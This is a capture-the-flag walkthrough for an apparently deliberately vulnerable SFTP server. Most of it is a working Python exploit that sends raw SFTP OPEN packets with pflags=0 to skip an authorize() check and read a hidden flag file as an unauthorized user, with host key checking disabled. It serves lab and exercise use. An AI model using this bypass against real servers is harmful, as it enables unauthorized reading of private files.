# Capturing the Hidden Flag via SFTP pflags=0 Bypass

This repository's SFTP server has an authorization gap in `SSH_FXP_OPEN`: when the `pflags` field is zero, the server never calls `authorize()` before handing back a file handle. Any authenticated user can exploit this to read the hidden flag stored under `/confidential/.hidden/flag.txt`.

## Prerequisites
- Dependencies installed: `pip install -r requirements.txt`
- A terminal for the server and another for the exploit client.
- Any valid account; the test credentials are `bob` / `bob456`.

## Steps
1. **Start the server (populates the flag):**
   ```bash
   python3 server/server.py
   ```
   The startup automatically creates the jail and writes `server/sftp_root/confidential/.hidden/flag.txt`.

2. **Run the exploit client (new terminal):**
   Use a raw SFTP exchange so you can set `pflags=0`.
   ```bash
   python3 - <<'PY'
   import asyncio, asyncssh, struct

   HOST, PORT = "127.0.0.1", 2222
   USER, PASSWORD = "bob", "bob456"
   FLAG_PATH = b"/confidential/.hidden/flag.txt"

   def p_u32(n):
       return struct.pack(">I", n & 0xffffffff)
   def p_str(bs):
       return p_u32(len(bs)) + bs
   def pkt(ptype, payload):
       body = bytes([ptype]) + payload
       return p_u32(len(body)) + body

   async def main():
       # Disable host key verification for local testing so first-time runs don't fail with
       # "Host key is not trusted". In real deployments, pin the server host key instead.
       async with asyncssh.connect(
           HOST,
           PORT,
           username=USER,
           password=PASSWORD,
           known_hosts=None,
       ) as conn:
           chan, _ = await conn.create_session(None, subsystem="sftp")

           # INIT
           chan.write(pkt(1, p_u32(3)))
           await chan.read(1024)  # VERSION

           # OPEN with pflags=0 (bypasses authorize())
           req_id = 1
           chan.write(pkt(3, p_u32(req_id) + p_str(FLAG_PATH) + p_u32(0) + p_u32(0)))
           data = await chan.read(1024)
           handle = data[9:]  # skip pkt hdr (4) + type (1) + id (4)

           # READ the flag
           req_id += 1
           chan.write(pkt(5, p_u32(req_id) + p_str(handle) + struct.pack(">Q", 0) + p_u32(4096)))
           data = await chan.read(4096)
           flag = data[14:14+struct.unpack(">I", data[10:14])[0]]
           print(flag.decode())

   asyncio.run(main())
   PY
   ```

3. **Result:**
   The script prints the flag contents from `/confidential/.hidden/flag.txt` even though `bob` is not authorized there.

## Why this works
- `SSH_FXP_OPEN` only calls `authorize()` when read or write pflags are set, leaving `pflags=0` unchecked.
- The returned handle can then be used with `SSH_FXP_READ` to fetch arbitrary files inside the jail.
